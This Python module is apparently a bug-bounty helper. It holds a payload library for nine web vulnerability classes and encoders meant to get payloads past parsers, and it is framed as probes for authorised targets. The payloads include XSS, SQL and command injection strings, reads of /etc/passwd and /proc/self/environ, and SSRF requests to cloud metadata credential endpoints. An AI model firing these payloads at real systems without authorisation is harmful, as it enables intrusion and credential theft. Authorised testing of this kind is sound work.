"""Payload library and encoders for testing in-scope targets.

Every string here is a probe, not an exploit: it is meant to be sent once, by
hand, against an authorised parameter, and verified before it is written up.
Nothing in this file targets a host of its own.
"""
from __future__ import annotations

import base64
import html
import sys
import urllib.parse
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import _bbcommon as common  # noqa: E402

_PAYLOADS: dict[str, tuple[str, list[str]]] = {
    "xss": (
        "Cross-site scripting. Start with the benign marker, escalate only after "
        "you see where the reflection lands.",
        [
            "bbx7q<script>alert(1)</script>",
            "\"><img src=x onerror=alert(1)>",
            "'><svg/onload=alert(1)>",
            "javascript:alert(1)",
            "\" autofocus onfocus=alert(1) x=\"",
            "<details open ontoggle=alert(1)>",
            "{{constructor.constructor('alert(1)')()}}",
            "${alert(1)}",
            "<img src=x onerror=alert(document.domain)>",
            "'-alert(1)-'",
        ],
    ),
    "sqli": (
        "SQL injection. Error, boolean and time probes — each proves something "
        "different, so run them in that order.",
        [
            "'",
            "\"",
            "' OR '1'='1",
            "' OR 1=1-- -",
            "') OR ('1'='1",
            "' AND 1=1-- -",
            "' AND 1=2-- -",
            "' UNION SELECT NULL-- -",
            "' UNION SELECT NULL,NULL,NULL-- -",
            "'; WAITFOR DELAY '0:0:5'-- -",
            "'||pg_sleep(5)-- -",
            "' AND SLEEP(5)-- -",
            "admin'-- -",
        ],
    ),
    "ssrf": (
        "Server-side request forgery. The metadata addresses prove cloud impact; "
        "the callback proves you control the destination.",
        [
            "http://127.0.0.1/",
            "http://localhost/",
            "http://[::1]/",
            "http://169.254.169.254/latest/meta-data/",
            "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://100.100.100.200/latest/meta-data/",
            "http://127.0.0.1:22/",
            "http://0.0.0.0/",
            "http://[0:0:0:0:0:ffff:127.0.0.1]/",
            "file:///etc/passwd",
            "gopher://127.0.0.1:6379/_INFO",
        ],
    ),
    "traversal": (
        "Path traversal. Depth varies by how the server joins the path, so the "
        "list climbs.",
        [
            "../../../etc/passwd",
            "../../../../etc/passwd",
            "..%2f..%2f..%2fetc%2fpasswd",
            "..%252f..%252f..%252fetc%252fpasswd",
            "....//....//....//etc/passwd",
            "/etc/passwd%00.png",
            "..\\..\\..\\windows\\win.ini",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "/proc/self/environ",
        ],
    ),
    "ssti": (
        "Server-side template injection. Arithmetic first: 49 is the proof, not "
        "the alert.",
        [
            "{{7*7}}",
            "${7*7}",
            "<%= 7*7 %>",
            "#{7*7}",
            "{{7*'7'}}",
            "{{config}}",
            "{{self.__class__.__mro__}}",
            "${{7*7}}",
            "@(7*7)",
        ],
    ),
    "redirect": (
        "Open redirect. Use a host you control as the destination so the proof is "
        "unambiguous.",
        [
            "https://example.org",
            "//example.org",
            "https://target.example.com@example.org",
            "/\\example.org",
            "https:example.org",
            "//example.org/%2f..",
            "https://example.org#@target.example.com",
        ],
    ),
    "nosqli": (
        "NoSQL injection. Operator injection in JSON bodies and query strings.",
        [
            "{\"$ne\": null}",
            "{\"$gt\": \"\"}",
            "{\"$regex\": \".*\"}",
            "admin' || '1'=='1",
            "{\"username\": {\"$ne\": null}, \"password\": {\"$ne\": null}}",
        ],
    ),
    "xxe": (
        "XML external entity. The file read is the proof; the callback is the "
        "stronger one.",
        [
            "<!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]><x>&e;</x>",
            "<!DOCTYPE x [<!ENTITY % p SYSTEM \"http://127.0.0.1:8000/x.dtd\">%p;]>",
            "<x xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include href=\"file:///etc/passwd\"/></x>",
        ],
    ),
    "cmdi": (
        "Command injection. Time-based first, because output is often swallowed.",
        [
            "; id",
            "| id",
            "|| id",
            "& id",
            "`id`",
            "$(id)",
            "; sleep 5",
            "| ping -c 1 127.0.0.1",
            "%0aid",
        ],
    ),
}

_ALIASES = {
    "cross-site scripting": "xss", "script": "xss",
    "sql": "sqli", "sql-injection": "sqli",
    "server-side request forgery": "ssrf",
    "path-traversal": "traversal", "lfi": "traversal", "directory-traversal": "traversal",
    "template-injection": "ssti",
    "open-redirect": "redirect",
    "nosql": "nosqli",
    "xml-external-entity": "xxe",
    "command-injection": "cmdi", "rce": "cmdi", "os-command": "cmdi",
}


def bb_payloads(vuln_class: str = "xss", encode: str = "") -> str:
    """Return probe payloads for a vulnerability class, optionally encoded.

    vuln_class: xss, sqli, ssrf, traversal, ssti, redirect, nosqli, xxe or cmdi
    encode: leave empty for raw, or url, url2, html, js, base64, hex
    """
    key = _ALIASES.get(vuln_class.strip().lower(), vuln_class.strip().lower())
    entry = _PAYLOADS.get(key)
    if entry is None:
        return (f"unknown class {vuln_class!r}. Available: " + ", ".join(sorted(_PAYLOADS)))

    blurb, payloads = entry
    if encode:
        payloads = [_encode(item, encode) for item in payloads]
    suffix = f" (encoded as {encode})" if encode else ""
    body = "\n".join(f"  {index:2d}. {item}" for index, item in enumerate(payloads, 1))
    return f"{key}{suffix} — {blurb}\n\n{body}\n\nSend one per request. Verify the effect before writing it up."


def _encode(value: str, style: str) -> str:
    style = style.strip().lower()
    if style == "url":
        return urllib.parse.quote(value, safe="")
    if style in ("url2", "double-url"):
        return urllib.parse.quote(urllib.parse.quote(value, safe=""), safe="")
    if style in ("html", "html-entity"):
        return html.escape(value, quote=True)
    if style in ("js", "javascript"):
        return "".join(f"\\x{ord(char):02x}" for char in value)
    if style in ("base64", "b64"):
        return base64.b64encode(value.encode()).decode()
    if style == "hex":
        return value.encode().hex()
    return value


def bb_payload_encode(value: str, style: str = "url") -> str:
    """Encode a payload so it survives a specific parser.

    value: the raw string to encode
    style: url, url2, html, js, base64 or hex
    """
    known = ("url", "url2", "double-url", "html", "html-entity", "js", "javascript",
             "base64", "b64", "hex")
    if style.strip().lower() not in known:
        return f"unknown style {style!r}. Available: {', '.join(known)}"
    return _encode(value, style)
